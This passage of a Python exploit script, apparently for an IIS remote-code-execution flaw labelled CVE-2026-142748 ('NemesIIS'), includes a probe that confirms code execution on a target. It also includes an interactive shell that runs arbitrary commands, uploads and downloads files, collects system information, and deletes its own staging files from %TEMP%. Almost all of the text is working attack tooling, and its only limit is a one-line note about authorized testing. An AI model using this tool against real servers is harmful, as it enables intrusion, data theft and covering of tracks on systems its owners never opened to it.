                              colorize("(unresolved - %%SystemDrive%%\\inetpub contents below)",
                                       _C.YELLOW)))
    else:
        print("  %-11s: %s" % ("Web root", colorize("(not found - appcmd/config unreadable)",
                                                   _C.YELLOW)))

    if data["inetpub"]:
        print("  %-11s: %s" % ("inetpub", colorize(", ".join(data["inetpub"]), _C.YELLOW)))
    print(colorize(rule, _C.CYAN, _C.BOLD))
    print()


def _split2(text):
    """Split 'A B' style arguments honoring double quotes."""
    try:
        import shlex
        parts = shlex.split(text, posix=False)
    except ValueError:
        parts = text.split()
    return [p.strip('"') for p in parts if p.strip()]


# --------------------------------------------------------------------------
# Interactive shell
# --------------------------------------------------------------------------

def interactive_shell(args, target_rel, machine, initial_cwd=None):
    cwd = initial_cwd
    info("Interactive shell opened. Type 'help' for built-ins; 'exit' or "
         "Ctrl+C/D to leave.")
    info("Each command = two requests (spawn + read); commands run "
         "synchronously.")
    if cwd:
        info("Shell starts in web root: %s" % cwd)
    else:
        # Fallback context probe when recon could not resolve a directory.
        ok, out, err, status, body = run_command(args, target_rel,
                                                 "whoami & echo --- & cd")
        if ok:
            sys.stdout.write(out + "\n")
            if err:
                sys.stderr.write(colorize(err, _C.RED) + "\n")
            p = last_path_line(out)
            if p:
                cwd = p
        else:
            bad("Context probe failed (status %s). The bug validated but "
                "the first command did not return output." % status)
            bad(diagnose(status, body))

    while True:
        label = "nemesiis"
        if machine:
            label += "@" + machine
        if cwd:
            label += "|" + cwd
        try:
            line = input(colorize(label, _C.CYAN, _C.BOLD)
                         + colorize("> ", _C.MAGENTA, _C.BOLD))
        except KeyboardInterrupt:
            print()
            continue
        except EOFError:
            print()
            break

        line = line.strip()
        if not line:
            continue
        low = line.lower()

        if low in ("exit", "quit", "bye"):
            break
        if low in ("help", "?"):
            print(SHELL_HELP)
            continue

        try:
            if low in ("cls", "clear"):
                sys.stdout.write("\x1b[2J\x1b[H")
                sys.stdout.flush()
                continue

            if low in ("pwd", "cd"):
                ok, out, err, status, body = run_command(args, target_rel,
                                                         "cd", cwd)
                if ok:
                    display_output(out, err)
                    p = last_path_line(out)
                    if p:
                        cwd = p
                else:
                    report_failure(args, status, body)
                continue

            if low.startswith("cd ") or re.match(r"^[A-Za-z]:$", line):
                cwd = shell_cd(args, target_rel, cwd, line[3:] if low.startswith("cd ") else line)
                continue

            if low.startswith("upload "):
                parts = _split2(line[len("upload "):])
                if len(parts) != 2:
                    bad("Usage: upload <remote-path> <local-path>")
                    continue
                shell_upload(args, target_rel, cwd, parts[0], parts[1])
                continue

            if low.startswith("download "):
                parts = _split2(line[len("download "):])
                if not parts or len(parts) > 2:
                    bad("Usage: download <remote-path> [local-path]")
                    continue
                shell_download(args, target_rel, cwd,
                               parts[0], parts[1] if len(parts) == 2 else "")
                continue

            if low == "sysinfo":
                ok, out, err, status, body = run_command(
                    args, target_rel, "whoami & ipconfig /all & systeminfo", cwd)
                if ok:
                    display_output(out, err)
                else:
                    report_failure(args, status, body)
                continue

            if line.startswith("!"):
                ok, out, err, status, body = run_command(
                    args, target_rel, line[1:].strip(), None)
                if ok:
                    display_output(out, err)
                else:
                    report_failure(args, status, body)
                continue

            # Default: plain command, run with the persistent directory.
            ok, out, err, status, body = run_command(args, target_rel, line, cwd)
            if ok:
                display_output(out, err)
            else:
                report_failure(args, status, body)

        except NetError as exc:
            bad(str(exc))
        except Exception as exc:  # keep the shell alive on local errors
            bad("local error: %r" % (exc,))

    # Best-effort cleanup of the staging files left in %TEMP%.
    try:
        run_command(args, target_rel,
                    "del %TEMP%\\" + OUT_FILE + " %TEMP%\\" + ERR_FILE + " 2>nul",
                    cwd)
        info("Staging files removed from %TEMP% (best effort).")
    except Exception:
        warn("Could not clean %TEMP% staging files automatically.")
    good("Shell closed.")


# --------------------------------------------------------------------------
# Probe
# --------------------------------------------------------------------------

def probe_target(args):
    """Fire the check payload at each candidate landing page until the
    randomized marker comes back. Returns (landing_page, machine_name)."""
    targets = resolve_targets(args)
    token = uuid.uuid4().hex

    info("Target    : %s" % args.target)
    info("Technique : %s" % ("page-cookieless (--page %s)" % args.page if args.page else "universal"))
    info("Candidates: %d WinSxS landing page(s)" % len(targets))
    info("Token     : %s" % token)

    counts = {}
    last_body = ""
    for target_rel in targets:
        label = target_rel if target_rel else ("(webroot page %s)" % args.page)
        result = send_attempt(args, target_rel, uuid.uuid4().hex[:8],
                              {TOKEN_HEADER: token}, CHECK_BODY)
        if result is None:          # --dry-run: paths only, no packets
            continue

        status, payload, path = result
        text = payload.decode("latin-1", "replace")
        last_body = text
        info("%s -> %s" % (label, status))
        counts[status] = counts.get(status, 0) + 1

        marker = RCE_PREFIX + token + ":"
        if marker in text:
            name = text.split(marker, 1)[1]
            name = re.split(r"[\s<>&\"']", name, 1)[0] or "(unknown)"
            good("VULNERABLE - code execution confirmed, host: %s"
                 % colorize(name, _C.GREEN, _C.BOLD))
            good("Landing page: %s" % (target_rel or args.page))
            return target_rel, name

    if args.dry_run:
        return None, None

    warn("Vulnerability NOT confirmed.")
    if counts:
        top = max(counts, key=counts.get)
        warn("%d candidate(s) tried; most common status %s (%d time(s))."
             % (sum(counts.values()), top, counts[top]))
        warn(diagnose(top, last_body))
        if args.base_path in ("", "/"):
            warn("If the target is a sub-application, retry with --base-path.")
    return None, None


# --------------------------------------------------------------------------
# CLI (all optional - the tool asks for the target itself)
# --------------------------------------------------------------------------

def build_parser():
    parser = argparse.ArgumentParser(
        prog="NemesIIS-CVE-2026-142748.py",
        description="CVE-2026-142748 (NemesIIS) interactive exploit - "
                    "authorized security testing only. Run with no arguments: "
                    "it asks for the target URL and opens an interactive shell.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="example:\n"
               "  python NemesIIS-CVE-2026-142748.py\n")
    parser.add_argument("--page", metavar="PATH",
                        help="use an existing VB-compilable page inside the "
                             "webroot instead of WinSxS enumeration, e.g. /v.aspx")
    parser.add_argument("--winsxs", action="append", metavar="DIR",
                        help="WinSxS directory name, repeatable; overrides the "
                             "candidate list")
    parser.add_argument("--winsxs-file", metavar="PATH",
                        help="custom candidate list (default winsxs.txt next to "
                             "this script)")
    parser.add_argument("--base-path", default="/",
                        help="application virtual directory, default /")
    parser.add_argument("--max-segment", type=int, default=MAX_SEGMENT_DEFAULT,
                        help="http.sys UrlSegmentMaxLength, default 260; raise "
                             "if the target changed the registry value")
    parser.add_argument("--dots", type=int, default=DOTS_DEFAULT,
                        help="number of '...' segments, default %d; raise for "
                             "deep webroots (Exchange/SharePoint)" % DOTS_DEFAULT)
    parser.add_argument("--timeout", type=float, default=30.0,
                        help="per-request timeout in seconds, default 30")
    parser.add_argument("--read-retries", type=int, default=4,
                        help="output read-back retries, default 4")
    parser.add_argument("--read-delay", type=float, default=0.5,
                        help="seconds between read-back retries, default 0.5")
    parser.add_argument("--proxy", metavar="HOST:PORT",
                        help="HTTP proxy (HTTPS goes through CONNECT)")
    parser.add_argument("--verbose", action="store_true",
                        help="print raw response heads and body prefixes")
    parser.add_argument("--dry-run", action="store_true",
                        help="print request paths only, send nothing")
    parser.add_argument("--no-color", action="store_true",
                        help="disable colored output")
    return parser


def _ask_target():
    """Prompt until a usable http(s) URL is entered."""
    while True:
        try:
            raw = input(colorize("[?]", _C.CYAN, _C.BOLD)
                        + " Target URL (e.g. http://192.0.2.10): ").strip()
        except (EOFError, KeyboardInterrupt):
            print()
            return None
        if not raw:
            warn("Enter a target URL.")
            continue
        if not re.match(r"^https?://", raw, re.I):
            raw = "http://" + raw
        parts = urlsplit(raw)
        if parts.scheme not in ("http", "https") or not parts.hostname:
            warn("That does not look like an http(s)://host[:port] URL.")
            continue
        return raw


def main(argv=None):
    args = build_parser().parse_args(argv)

    set_color(not args.no_color)
    _enable_ansi_on_windows()
    banner()

    target = _ask_target()
    if target is None:
        warn("No target entered - bye.")
        return 130
    args.target = target

    try:
        landing, machine = probe_target(args)
        if landing is None:
            return 1
        data = recon(args, landing, machine)
        print_recon(args, data)
        start_dir = data["webroots"][0] if data["webroots"] else None
        return interactive_shell(args, landing, machine, initial_cwd=start_dir) or 0
    except NetError as exc:
        bad(str(exc))
        return 1
    except KeyboardInterrupt:
        warn("Interrupted")
        return 130
    except OSError as exc:
        bad("system error: %s" % exc)
        return 1


if __name__ == "__main__":
    sys.exit(main())
